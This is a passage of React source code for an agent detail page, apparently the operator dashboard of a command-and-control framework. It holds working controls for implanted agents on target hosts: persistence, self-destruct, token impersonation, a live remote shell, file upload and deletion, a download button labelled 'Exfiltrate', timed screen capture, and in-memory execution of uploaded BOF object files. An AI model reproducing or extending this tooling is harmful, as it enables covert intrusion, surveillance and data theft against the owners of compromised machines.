                <button onClick={() => handleQuickAction('persist', {})} className="btn btn-secondary" style={{ padding: '5px 7px', justifyContent: 'flex-start', fontSize: 11, fontWeight: 500 }}>
                  <ShieldAlert size={12} style={{ color: 'var(--color-warning)', flexShrink: 0 }} /> Persist
                </button>
                <button onClick={() => setConfirmState({
                  open: true,
                  title: 'Self Destruct Agent',
                  message: 'Remove agent binary from the target host? This action cannot be undone.',
                  confirmLabel: 'Self Destruct',
                  onConfirm: () => {
                    setConfirmState((s) => ({ ...s, open: false }));
                    handleQuickAction('self_destruct', {});
                  },
                })} className="btn btn-danger" style={{ padding: '5px 7px', justifyContent: 'flex-start', fontSize: 11, fontWeight: 500 }}>
                  <Bomb size={12} style={{ flexShrink: 0 }} /> Destruct
                </button>
              </div>
            </div>

            {/* Notes */}
            <div style={{ padding: '10px 12px', flex: 1 }}>
              <div style={{ fontSize: 10, fontWeight: 600, color: 'var(--color-text-muted)', textTransform: 'uppercase', letterSpacing: '0.06em', marginBottom: 6 }}>Notes</div>
              <textarea
                placeholder="Operator notes..."
                defaultValue={(() => { try { return JSON.parse(agent.metadata || '{}').notes || ''; } catch { return ''; } })()}
                onBlur={async (e) => {
                  const notes = e.target.value;
                  let metadata = {};
                  try { metadata = JSON.parse(agent.metadata || '{}'); } catch { /* ignore invalid JSON */ }
                  if (metadata.notes === notes) return;
                  metadata.notes = notes;
                  await agentsApi.updateMetadata(id, metadata);
                  addToast('Notes saved', 'success');
                }}
                className="input"
                style={{ minHeight: 72, resize: 'vertical', fontSize: 11, lineHeight: 1.45 }}
              />
            </div>
          </div>
            <div
              className={`split-resizer ${resizingInspector ? 'dragging' : ''}`}
              onMouseDown={() => setResizingInspector(true)}
              title="Drag to resize inspector"
            />
          </>
        )}

        {/* Center Panel */}
        <div style={{ flex: 1, display: 'flex', flexDirection: 'column', overflow: 'hidden', minHeight: 0, background: 'var(--color-background)' }}>
          {/* Tabs header */}
          <div style={{ height: 34, flexShrink: 0, display: 'flex', borderBottom: '1px solid var(--color-border)', background: 'var(--color-surface)', padding: '0 10px', gap: 2 }}>
            {[
              { id: 'console', label: 'Console', icon: TerminalIcon },
              { id: 'pty', label: 'Live Shell (PTY)', icon: TerminalIcon },
              { id: 'processes', label: 'Processes', icon: Cpu },
              { id: 'network', label: 'Network', icon: Globe },
              { id: 'files', label: 'Files', icon: Folder },
              { id: 'screen', label: 'Screen', icon: Monitor },
              { id: 'bof', label: 'BOF Runner', icon: Zap },
            ].map(tab => (
              <button key={tab.id} onClick={() => setActiveTab(tab.id)}
                style={{ display: 'flex', alignItems: 'center', gap: 6, padding: '0 12px', height: '100%', background: 'none', border: 'none', borderBottom: activeTab === tab.id ? '2px solid var(--color-primary)' : '2px solid transparent', color: activeTab === tab.id ? 'var(--color-text-header)' : 'var(--color-text-muted)', fontSize: 11.5, fontWeight: activeTab === tab.id ? 600 : 500, cursor: 'pointer', fontFamily: 'var(--font-sans)', transition: 'color 0.12s' }}>
                <tab.icon size={13} style={{ color: activeTab === tab.id ? 'var(--color-primary)' : 'inherit' }} />
                {tab.label}
              </button>
            ))}
          </div>

          {/* ── Console Tab ── */}
          {activeTab === 'console' && (
            <div style={{ flex: 1, display: 'flex', flexDirection: 'column', overflow: 'hidden', minHeight: 0, position: 'relative' }}>
              {/* Terminal Toolbar */}
              <div style={{ height: 28, flexShrink: 0, display: 'flex', alignItems: 'center', justifyContent: 'space-between', padding: '0 12px', borderBottom: '1px solid var(--color-border-muted)', background: 'var(--color-surface)' }}>
                <div style={{ display: 'flex', alignItems: 'center', gap: 6, flex: 1, maxWidth: 260 }}>
                  <Search size={11} style={{ color: 'var(--color-text-dim)', flexShrink: 0 }} />
                  <input
                    type="text"
                    value={consoleFilter}
                    onChange={(e) => setConsoleFilter(e.target.value)}
                    placeholder="Filter output..."
                    style={{ flex: 1, background: 'transparent', border: 'none', outline: 'none', color: 'var(--color-text)', fontSize: 11, fontFamily: 'var(--font-sans)' }}
                  />
                </div>
                <div style={{ display: 'flex', alignItems: 'center', gap: 8 }}>
                  <button
                    type="button"
                    onClick={() => setAutoScroll((v) => !v)}
                    style={{
                      background: autoScroll ? 'rgba(59,130,246,0.12)' : 'transparent',
                      border: '1px solid var(--color-border)',
                      borderRadius: 3,
                      padding: '1px 7px',
                      fontSize: 10.5,
                      color: autoScroll ? 'var(--color-primary)' : 'var(--color-text-muted)',
                      cursor: 'pointer',
                      fontWeight: 500,
                    }}
                  >
                    Auto-scroll: {autoScroll ? 'On' : 'Off'}
                  </button>
                  <button
                    type="button"
                    onClick={() => {
                      const now = new Date().toISOString();
                      localStorage.setItem(`bytecode_clear_${id}`, now);
                      setClearedAt(now);
                    }}
                    title="Clear terminal (Ctrl+L)"
                    style={{
                      background: 'transparent',
                      border: '1px solid var(--color-border)',
                      borderRadius: 3,
                      padding: '1px 7px',
                      fontSize: 10.5,
                      color: 'var(--color-text-muted)',
                      cursor: 'pointer',
                      fontWeight: 500,
                    }}
                  >
                    Clear
                  </button>
                </div>
              </div>

              <div className="scroll-area" style={{ flex: 1, padding: '12px 16px', display: 'flex', flexDirection: 'column', gap: 12 }}>
                {(() => {
                  const sortedResults = [...results].sort((a, b) => new Date(a.created_at) - new Date(b.created_at));
                  let allItems = [...sortedResults, ...localEntries, ...pendingTasks].sort((a, b) => new Date(a.created_at) - new Date(b.created_at));
                  if (clearedAt) allItems = allItems.filter(item => new Date(item.created_at).getTime() > new Date(clearedAt).getTime());
                  if (consoleFilter.trim()) {
                    const q = consoleFilter.trim().toLowerCase();
                    allItems = allItems.filter(item =>
                      (item.task_type || '').toLowerCase().includes(q) ||
                      (item.output || '').toLowerCase().includes(q) ||
                      (item.task_payload || '').toLowerCase().includes(q)
                    );
                  }

                  if (allItems.length === 0) {
                    return <div className="dash-empty"><p>No console history. Type 'help' or run a command.</p></div>;
                  }

                  return allItems.map((res) => {
                    const isPending = !res.status || res.status === 'pending';
                    const payload = typeof res.task_payload === 'string' ? JSON.parse(res.task_payload) : (res.task_payload || {});
                    return (
                      <div key={res.id} style={{ display: 'flex', flexDirection: 'column', gap: 4 }}>
                        <div style={{ display: 'flex', alignItems: 'center', gap: 6, fontSize: 10.5 }}>
                          <span style={{ fontFamily: 'var(--font-mono)', color: 'var(--color-text-dim)' }}>{format(new Date(res.created_at), 'HH:mm:ss')}</span>
                          <span className="type-badge" style={{ fontSize: 9.5, padding: '1px 5px' }}>{(res.task_type || 'task').replace('_json', '')}</span>
                          {isPending ? <Loader2 size={11} style={{ color: 'var(--color-primary)', animation: 'spin 1s linear infinite' }} />
                            : res.status === 'success' ? <CheckCircle2 size={11} style={{ color: 'var(--color-success)' }} />
                            : <AlertCircle size={11} style={{ color: 'var(--color-error)' }} />}
                        </div>
                        <div style={{ paddingLeft: 10, borderLeft: '1px solid var(--color-border)' }}>
                          <div style={{ fontFamily: 'var(--font-mono)', fontSize: 11.5, color: 'var(--color-text-header)', marginBottom: isPending ? 0 : 5 }}>
                            <span style={{ color: 'var(--color-primary)', marginRight: 6 }}>$</span>
                            {payload.command || res.task_type}
                          </div>
                          {!isPending && renderOutput(res)}
                        </div>
                      </div>
                    );
                  });
                })()}
                <div ref={resultEndRef} />
              </div>

              {/* Prompt bar */}
              <form onSubmit={handleCommand} style={{ height: 38, flexShrink: 0, padding: '0 10px', borderTop: '1px solid var(--color-border)', background: 'var(--color-surface)', display: 'flex', alignItems: 'center', gap: 8 }}>
                <span style={{ color: 'var(--color-primary)', fontFamily: 'var(--font-mono)', fontWeight: 700, fontSize: 12 }}>$</span>
                <input type="text" value={command} onChange={e => setCommand(e.target.value)} onKeyDown={handleKeyDown}
                  placeholder="Enter command or 'help'..." style={{ flex: 1, background: 'transparent', border: 'none', outline: 'none', color: 'var(--color-text-header)', fontFamily: 'var(--font-mono)', fontSize: 12 }} disabled={executing} />
                <button type="submit" disabled={executing || !command.trim()} className="btn btn-primary" style={{ padding: '4px 10px', fontSize: 11 }}>
                  {executing ? <Loader2 size={12} style={{ animation: 'spin 1s linear infinite' }} /> : <Send size={12} />} Run
                </button>
              </form>
            </div>
          )}

          {/* ── Live Shell (PTY) Tab ── */}
          {activeTab === 'pty' && (
            <React.Suspense fallback={<div className="dash-loading" style={{ flex: 1 }}><Loader2 size={20} style={{ color: 'var(--color-primary)', animation: 'spin 1s linear infinite' }} /><p>Loading terminal...</p></div>}>
              <LiveTerminal agentId={id} os={agent.os} />
            </React.Suspense>
          )}

          {/* ── Processes Tab ── */}
          {activeTab === 'processes' && (
            <div style={{ flex: 1, display: 'flex', flexDirection: 'column', overflow: 'hidden', minHeight: 0, padding: 20 }}>
              <div style={{ display: 'flex', gap: 10, marginBottom: 12, alignItems: 'center' }}>
                <input type="text" placeholder="Search processes..." value={psSearchQuery} onChange={e => setPsSearchQuery(e.target.value)} className="input" style={{ flex: 1 }} />
                <button
                  type="button"
                  onClick={() => handleQuickAction('revert_self', {})}
                  className="btn btn-secondary"
                  title="Revert impersonated token back to self"
                >
                  <MousePointer2 size={13} /> Revert Token
                </button>
                <button
                  type="button"
                  onClick={() => setIsMonitoring(v => !v)}
                  className={isMonitoring ? 'btn btn-primary' : 'btn btn-secondary'}
                  title="Auto-refresh every 5s"
                >
                  <ActivityIcon size={13} /> Live: {isMonitoring ? 'On' : 'Off'}
                </button>
                <button onClick={() => handleQuickAction('ps_json', {})} className="btn btn-primary">
                  <RefreshCw size={14} /> Refresh Processes
                </button>
              </div>
              <div className="card scroll-area" style={{ flex: 1, minHeight: 0 }}>
                <table className="dash-table">
                  <thead>
                    <tr>
                      <th onClick={() => toggleSort(setPsSort, 'pid')} style={{ cursor: 'pointer' }}>PID{sortArrow(psSort, 'pid')}</th>
                      <th onClick={() => toggleSort(setPsSort, 'name')} style={{ cursor: 'pointer' }}>Process{sortArrow(psSort, 'name')}</th>
                      <th onClick={() => toggleSort(setPsSort, 'ppid')} style={{ cursor: 'pointer' }}>PPID{sortArrow(psSort, 'ppid')}</th>
                      <th onClick={() => toggleSort(setPsSort, 'threads')} style={{ cursor: 'pointer' }}>Threads{sortArrow(psSort, 'threads')}</th>
                      <th>Actions</th>
                    </tr>
                  </thead>
                  <tbody>
                    {psList ? (
                      sortItems(psList.filter(p => p.name?.toLowerCase().includes(psSearchQuery.toLowerCase())), psSort).map(proc => (
                        <tr key={proc.pid}>
                          <td style={{ fontFamily: 'var(--font-mono)', color: 'var(--color-primary)', fontWeight: 600 }}>{proc.pid}</td>
                          <td style={{ fontWeight: 600, color: 'var(--color-text-header)' }}>{proc.name}</td>
                          <td style={{ fontFamily: 'var(--font-mono)', color: 'var(--color-text-muted)' }}>{proc.ppid || '—'}</td>
                          <td style={{ fontFamily: 'var(--font-mono)', color: 'var(--color-text-muted)' }}>{proc.threads || '—'}</td>
                          <td>
                            <div style={{ display: 'flex', alignItems: 'center', gap: 6 }}>
                              <button onClick={() => handleQuickAction('impersonate', { pid: proc.pid })} className="btn btn-secondary" style={{ padding: '3px 8px', fontSize: 10 }} title="Impersonate process token">
                                <ShieldCheck size={11} /> Impersonate
                              </button>
                              <button onClick={() => handleQuickAction('kill', { pid: proc.pid })} className="btn btn-danger" style={{ padding: '3px 8px', fontSize: 10 }}>Kill</button>
                            </div>
                          </td>
                        </tr>
                      ))
                    ) : (
                      <tr><td colSpan={5} style={{ textAlign: 'center', padding: 40, color: 'var(--color-text-dim)' }}>No process data available. Click Refresh Processes.</td></tr>
                    )}
                  </tbody>
                </table>
              </div>
            </div>
          )}

          {/* ── Network Tab ── */}
          {activeTab === 'network' && (
            <div style={{ flex: 1, display: 'flex', flexDirection: 'column', overflow: 'hidden', minHeight: 0, padding: 20 }}>
              <div style={{ display: 'flex', gap: 10, marginBottom: 12, alignItems: 'center' }}>
                <input type="text" placeholder="Search IP or status..." value={netSearchQuery} onChange={e => setNetSearchQuery(e.target.value)} className="input" style={{ flex: 1 }} />
                <button
                  type="button"
                  onClick={() => setIsMonitoring(v => !v)}
                  className={isMonitoring ? 'btn btn-primary' : 'btn btn-secondary'}
                  title="Auto-refresh every 5s"
                >
                  <ActivityIcon size={13} /> Live: {isMonitoring ? 'On' : 'Off'}
                </button>
                <button onClick={() => handleQuickAction('netstat_json', {})} className="btn btn-primary">
                  <RefreshCw size={14} /> Refresh Network
                </button>
              </div>
              <div className="card scroll-area" style={{ flex: 1, minHeight: 0 }}>
                <table className="dash-table">
                  <thead>
                    <tr>
                      <th onClick={() => toggleSort(setNetSort, 'proto')} style={{ cursor: 'pointer' }}>Proto{sortArrow(netSort, 'proto')}</th>
                      <th onClick={() => toggleSort(setNetSort, 'local')} style={{ cursor: 'pointer' }}>Local Address{sortArrow(netSort, 'local')}</th>
                      <th onClick={() => toggleSort(setNetSort, 'remote')} style={{ cursor: 'pointer' }}>Remote Address{sortArrow(netSort, 'remote')}</th>
                      <th onClick={() => toggleSort(setNetSort, 'state')} style={{ cursor: 'pointer' }}>State{sortArrow(netSort, 'state')}</th>
                    </tr>
                  </thead>
                  <tbody>
                    {netList ? (
                      sortItems(netList.filter(c => (c.local || '').includes(netSearchQuery) || (c.remote || '').includes(netSearchQuery) || (c.state || '').toLowerCase().includes(netSearchQuery.toLowerCase())), netSort).map((conn, i) => (
                        <tr key={i}>
                          <td><span className="type-badge">{conn.proto || 'TCP'}</span></td>
                          <td style={{ fontFamily: 'var(--font-mono)', color: 'var(--color-text-header)' }}>{conn.local}</td>
                          <td style={{ fontFamily: 'var(--font-mono)', color: 'var(--color-text-muted)' }}>{conn.remote}</td>
                          <td><span className={`status-pill ${conn.state === 'ESTABLISHED' ? 'online' : 'offline'}`}>{conn.state}</span></td>
                        </tr>
                      ))
                    ) : (
                      <tr><td colSpan={4} style={{ textAlign: 'center', padding: 40, color: 'var(--color-text-dim)' }}>No network data available. Click Refresh Network.</td></tr>
                    )}
                  </tbody>
                </table>
              </div>
            </div>
          )}

          {/* ── Files Tab ── */}
          {activeTab === 'files' && (
            <div style={{ flex: 1, display: 'flex', flexDirection: 'column', overflow: 'hidden', minHeight: 0, padding: 20 }}>
              {/* Path bar & controls */}
              <div style={{ display: 'flex', gap: 10, marginBottom: 12, alignItems: 'center' }}>
                <button 
                  onClick={() => {
                    const currentPath = getLatestLsResult()?.path || '.';
                    const parentPath = currentPath.split(/[\\/]/).slice(0, -1).join(currentPath.includes('\\') ? '\\' : '/') || '.';
                    handleQuickAction('ls', { path: parentPath });
                  }} 
                  className="btn btn-secondary"
                  style={{ padding: '6px 12px', fontSize: 11, display: 'flex', alignItems: 'center', gap: 4 }}
                  title="Go to parent directory"
                >
                  <ChevronLeft size={14} /> Up
                </button>
                <div style={{ flex: 1, position: 'relative', display: 'flex', alignItems: 'center' }}>
                  <input type="text" placeholder="Search directory..." value={fileSearchQuery} onChange={e => setFileSearchQuery(e.target.value)} className="input" style={{ width: '100%' }} />
                </div>
                <button onClick={() => {
                  const input = document.createElement('input');
                  input.type = 'file';
                  input.onchange = (e) => {
                    const file = e.target.files?.[0];
                    if (!file) return;
                    const reader = new FileReader();
                    reader.onload = async () => {
                      const base64Data = String(reader.result || '').split(',')[1] || '';
                      const currentDir = getLatestLsResult()?.path || '.';
                      const destPath = joinPath(currentDir, file.name);
                      await handleQuickAction('upload', { path: destPath, content: base64Data, base64: true });
                      handleQuickAction('ls', { path: currentDir });
                    };
                    reader.readAsDataURL(file);
                  };
                  input.click();
                }} className="btn btn-secondary" style={{ padding: '6px 12px', fontSize: 11 }} title="Upload file to current directory">
                  <Upload size={13} /> Upload
                </button>
                <button onClick={() => handleQuickAction('ls', { path: getLatestLsResult()?.path || '.' })} className="btn btn-primary" style={{ padding: '6px 12px', fontSize: 11 }}>
                  <RefreshCw size={14} /> Refresh Directory
                </button>
              </div>

              {/* Clickable path breadcrumbs */}
              {getLatestLsResult()?.path && (() => {
                const rawPath = getLatestLsResult().path;
                const sep = rawPath.includes('\\') ? '\\' : '/';
                const parts = rawPath.split(/[\\/]/).filter(Boolean);
                const isUnixRoot = rawPath.startsWith('/');
                return (
                  <div style={{ display: 'flex', alignItems: 'center', flexWrap: 'wrap', gap: 2, fontSize: 11, fontFamily: 'var(--font-mono)', color: 'var(--color-text-dim)', marginBottom: 8, padding: '4px 8px', borderRadius: 4, background: 'var(--color-surface-raised)', border: '1px solid var(--color-border-muted)' }}>
                    {isUnixRoot && (
                      <button type="button" onClick={() => handleQuickAction('ls', { path: '/' })}
                        style={{ background: 'none', border: 'none', color: 'var(--color-primary)', cursor: 'pointer', padding: '0 2px', fontFamily: 'inherit', fontSize: 'inherit' }}>/</button>
                    )}
                    {parts.map((part, idx) => {
                      const targetPath = (isUnixRoot ? '/' : '') + parts.slice(0, idx + 1).join(sep) + (sep === '\\' && idx === 0 && part.endsWith(':') ? '\\' : '');
                      const isLast = idx === parts.length - 1;
                      return (
                        <React.Fragment key={targetPath + idx}>
                          {idx > 0 && <span style={{ color: 'var(--color-text-dim)' }}>{sep}</span>}
                          <button
                            type="button"
                            onClick={() => !isLast && handleQuickAction('ls', { path: targetPath })}
                            style={{
                              background: 'none',
                              border: 'none',
                              color: isLast ? 'var(--color-text-header)' : 'var(--color-primary)',
                              fontWeight: isLast ? 600 : 500,
                              cursor: isLast ? 'default' : 'pointer',
                              padding: '0 2px',
                              fontFamily: 'inherit',
                              fontSize: 'inherit',
                            }}
                          >
                            {part}
                          </button>
                        </React.Fragment>
                      );
                    })}
                  </div>
                );
              })()}

              <div className="card scroll-area" style={{ flex: 1, minHeight: 0, overflowX: 'auto' }}>
                <table className="dash-table" style={{ width: '100%' }}>
                  <thead>
                    <tr>
                      <th onClick={() => toggleSort(setFileSort, 'name')} style={{ cursor: 'pointer' }}>Name{sortArrow(fileSort, 'name')}</th>
                      <th onClick={() => toggleSort(setFileSort, 'size')} style={{ cursor: 'pointer', width: 90 }}>Size{sortArrow(fileSort, 'size')}</th>
                      <th onClick={() => toggleSort(setFileSort, 'is_dir')} style={{ cursor: 'pointer', width: 70 }}>Type{sortArrow(fileSort, 'is_dir')}</th>
                      <th style={{ textAlign: 'right', paddingRight: 12, width: 210 }}>Actions</th>
                    </tr>
                  </thead>
                  <tbody>
                    {getLatestLsResult()?.files ? (
                      sortItems(getLatestLsResult().files.filter(f => f.name?.toLowerCase().includes(fileSearchQuery.toLowerCase())), fileSort).map((file, i) => {
                        const fullFilePath = joinPath(getLatestLsResult().path, file.name);
                        return (
                          <tr key={i} onClick={() => file.is_dir && handleQuickAction('ls', { path: fullFilePath })} style={{ cursor: file.is_dir ? 'pointer' : 'default' }}>
                            <td style={{ fontWeight: 500, color: file.is_dir ? 'var(--color-primary)' : 'var(--color-text)', maxWidth: 260, overflow: 'hidden', textOverflow: 'ellipsis', whiteSpace: 'nowrap' }} title={file.name}>
                              <span style={{ display: 'inline-flex', alignItems: 'center', gap: 6 }}>
                                {file.is_dir ? <Folder size={13} style={{ color: 'var(--color-primary)', flexShrink: 0 }} /> : <FileText size={13} style={{ color: 'var(--color-text-muted)', flexShrink: 0 }} />}
                                <span style={{ overflow: 'hidden', textOverflow: 'ellipsis' }}>{file.name}</span>
                              </span>
                            </td>
                            <td style={{ fontFamily: 'var(--font-mono)', color: 'var(--color-text-muted)' }}>{file.size || '—'}</td>
                            <td><span className="os-badge">{file.is_dir ? 'DIR' : 'FILE'}</span></td>
                            <td style={{ textAlign: 'right', paddingRight: 12 }}>
                              <div style={{ display: 'flex', alignItems: 'center', justifyContent: 'flex-end', gap: 6 }}>
                                {file.is_dir ? (
                                  <button onClick={(e) => { e.stopPropagation(); handleQuickAction('ls', { path: fullFilePath }); }} className="btn btn-secondary" style={{ padding: '3px 8px', fontSize: 10 }}>
                                    Open
                                  </button>
                                ) : (
                                  <>
                                    <button onClick={(e) => { e.stopPropagation(); handleQuickAction('cat', { path: fullFilePath }); setActiveTab('console'); }} className="btn btn-secondary" style={{ padding: '3px 8px', fontSize: 10 }} title="View text content">
                                      View
                                    </button>
                                    <button
                                      disabled={downloadingPath === fullFilePath}
                                      onClick={async (e) => {
                                        e.stopPropagation();
                                        setDownloadingPath(fullFilePath);
                                        const res = await handleQuickAction('download', { path: fullFilePath });
                                        const taskId = res?.task?.id || res?.id;
                                        if (taskId) {
                                          pendingDownloadsRef.current.set(taskId, { path: fullFilePath, filename: file.name, startedAt: Date.now() });
                                        } else {
                                          setDownloadingPath(null);
                                        }
                                      }}
                                      className="btn btn-primary"
                                      style={{ padding: '3px 8px', fontSize: 10, display: 'flex', alignItems: 'center', gap: 4, opacity: downloadingPath === fullFilePath ? 0.6 : 1 }}
                                      title="Exfiltrate & Download file"
                                    >
                                      {downloadingPath === fullFilePath ? <Loader2 size={11} style={{ animation: 'spin 1s linear infinite' }} /> : <Download size={11} />}
                                      {downloadingPath === fullFilePath ? 'Fetching...' : 'Download'}
                                    </button>
                                  </>
                                )}
                                <button onClick={(e) => {
                                  e.stopPropagation();
                                  setConfirmState({
                                    open: true,
                                    title: 'Delete Remote File',
                                    message: `Delete '${file.name}' from the target host?`,
                                    confirmLabel: 'Delete',
                                    onConfirm: () => {
                                      setConfirmState((s) => ({ ...s, open: false }));
                                      handleQuickAction('rm', { path: fullFilePath });
                                    },
                                  });
                                }} className="btn btn-danger" style={{ padding: '3px 8px', fontSize: 10, display: 'flex', alignItems: 'center', gap: 4 }} title="Delete item from target">
                                  <Trash2 size={11} /> Delete
                                </button>
                              </div>
                            </td>
                          </tr>
                        );
                      })
                    ) : (
                      <tr><td colSpan={4} style={{ textAlign: 'center', padding: 40, color: 'var(--color-text-dim)' }}>No file manifest loaded. Click Refresh Directory.</td></tr>
                    )}
                  </tbody>
                </table>
              </div>
            </div>
          )}

          {/* ── Live Screen Viewer Tab ── */}
          {activeTab === 'screen' && (
            <div style={{ flex: 1, display: 'flex', flexDirection: 'column', overflow: 'hidden', minHeight: 0, padding: 16, gap: 12 }}>
              <div style={{ display: 'flex', alignItems: 'center', justifyContent: 'space-between', gap: 10 }}>
                <div style={{ display: 'flex', alignItems: 'center', gap: 8 }}>
                  <button type="button" onClick={() => handleQuickAction('screenshot', {})} className="btn btn-primary">
                    <Monitor size={13} /> Capture Now
                  </button>
                  <button
                    type="button"
                    onClick={() => setScreenWatch(v => !v)}
                    className={screenWatch ? 'btn btn-primary' : 'btn btn-secondary'}
                  >
                    <ActivityIcon size={13} /> Live Watch: {screenWatch ? 'On' : 'Off'}
                  </button>
                  <select
                    value={screenIntervalMs}
                    onChange={(e) => setScreenIntervalMs(Number(e.target.value))}
                    style={{ background: 'var(--color-surface-raised)', border: '1px solid var(--color-border)', borderRadius: 4, color: 'var(--color-text)', fontSize: 11, padding: '4px 8px', outline: 'none' }}
                  >
                    <option value={3000}>Every 3s</option>
                    <option value={5000}>Every 5s</option>
                    <option value={10000}>Every 10s</option>
                  </select>
                </div>

                <div style={{ display: 'flex', alignItems: 'center', gap: 8 }}>
                  {latestScreenshot && (
                    <span style={{ fontSize: 11, fontFamily: 'var(--font-mono)', color: 'var(--color-text-muted)' }}>
                      Captured {format(new Date(latestScreenshot.createdAt), 'HH:mm:ss')}
                    </span>
                  )}
                  <select
                    value={screenZoom}
                    onChange={(e) => setScreenZoom(e.target.value)}
                    style={{ background: 'var(--color-surface-raised)', border: '1px solid var(--color-border)', borderRadius: 4, color: 'var(--color-text)', fontSize: 11, padding: '4px 8px', outline: 'none' }}
                  >
                    <option value="fit">Fit Window</option>
                    <option value="100">100%</option>
                    <option value="150">150%</option>
                  </select>
                  {latestScreenshot && (
                    <button
                      type="button"
                      onClick={async () => {
                        const res = await fetch(latestScreenshot.dataUri);
                        const blob = await res.blob();
                        triggerBlobDownload(blob, `screen_${agent.hostname}_${Date.now()}.png`);
                      }}
                      className="btn btn-secondary"
                    >
                      <Download size={12} /> Save PNG
                    </button>
                  )}
                </div>
              </div>

              <div className="card scroll-area" style={{ flex: 1, minHeight: 0, display: 'flex', alignItems: 'center', justifyContent: 'center', padding: 12, background: '#06080b' }}>
                {latestScreenshot ? (
                  <img
                    src={latestScreenshot.dataUri}
                    alt="Live target screen"
                    style={{
                      maxWidth: screenZoom === 'fit' ? '100%' : 'none',
                      maxHeight: screenZoom === 'fit' ? '100%' : 'none',
                      width: screenZoom === '150' ? '150%' : screenZoom === '100' ? 'auto' : undefined,
                      borderRadius: 4,
                      border: '1px solid var(--color-border)',
                      objectFit: 'contain',
                    }}
                  />
                ) : (
                  <div style={{ textAlign: 'center', color: 'var(--color-text-dim)' }}>
                    <Monitor size={32} style={{ margin: '0 auto 8px', opacity: 0.35 }} />
                    <p style={{ fontSize: 12 }}>No screen capture yet. Click &quot;Capture Now&quot; or enable Live Watch.</p>
                  </div>
                )}
              </div>
            </div>
          )}

          {/* ── BOF Runner Tab ── */}
          {activeTab === 'bof' && (
            <div style={{ flex: 1, display: 'flex', alignItems: 'center', justifyCenter: 'center', padding: 40 }}>
              <div style={{ maxWidth: 400, width: '100%', margin: '0 auto', textAlign: 'center', display: 'flex', flexDirection: 'column', gap: 16 }}>
                <div style={{ width: 48, height: 48, borderRadius: 12, background: 'rgba(59,130,246,0.1)', color: 'var(--color-primary)', display: 'flex', alignItems: 'center', justifyContent: 'center', margin: '0 auto' }}>
                  <Zap size={24} />
                </div>
                <div>
                  <h3 style={{ fontSize: 16, fontWeight: 700, color: 'var(--color-text-header)', marginBottom: 4 }}>In-Memory BOF Runner</h3>
                  <p style={{ fontSize: 12, color: 'var(--color-text-muted)', lineHeight: 1.5 }}>Execute unmanaged C COFF object files directly in target memory.</p>
                </div>
                <input type="text" id="bof-entry" placeholder="Entry point (default: go)" className="input" />
                <button onClick={() => {
                  const input = document.createElement('input'); input.type = 'file'; input.accept = '.o';
                  input.onchange = async (e) => {
                    const file = e.target.files[0]; if (!file) return;
                    const reader = new FileReader();
                    reader.onload = async () => {
                      const base64Data = reader.result.split(',')[1];
                      const entryInput = document.getElementById('bof-entry');
                      const entry = (entryInput && entryInput.value) || 'go';
                      handleQuickAction('bof_run', { bof_data: base64Data, entry });
                      setActiveTab('console');
                    };
                    reader.readAsDataURL(file);
                  };
                  input.click();
                }} className="btn btn-primary" style={{ padding: '10px 16px' }}>
                  <Download size={14} /> Select & Execute .O File
                </button>
              </div>
            </div>
          )}
        </div>
      </div>

      {/* Floating Toast Notifications */}
      <div style={{ position: 'fixed', bottom: 32, right: 20, display: 'flex', flexDirection: 'column', gap: 8, zIndex: 99, pointerEvents: 'none' }}>
        {toasts.map(toast => (
          <div key={toast.id} style={{ pointerEvents: 'auto', padding: '8px 12px', borderRadius: 4, background: 'var(--color-surface)', border: '1px solid var(--color-border)', color: toast.type === 'success' ? 'var(--color-success)' : toast.type === 'error' ? 'var(--color-error)' : 'var(--color-text)', fontSize: 11.5, fontWeight: 600, display: 'flex', alignItems: 'center', gap: 8, boxShadow: '0 4px 16px rgba(0,0,0,0.3)' }}>
            {toast.type === 'success' ? <CheckCircle2 size={13} /> : toast.type === 'error' ? <AlertCircle size={13} /> : <ActivityIcon size={13} />}
            <span>{toast.title}</span>
          </div>
        ))}
      </div>

      <ConfirmDialog
        open={confirmState.open}
        title={confirmState.title}
        message={confirmState.message}
        confirmLabel={confirmState.confirmLabel}
        onConfirm={confirmState.onConfirm}
        onCancel={() => setConfirmState((s) => ({ ...s, open: false }))}
      />
    </div>
  );
};

export default AgentDetailPage;
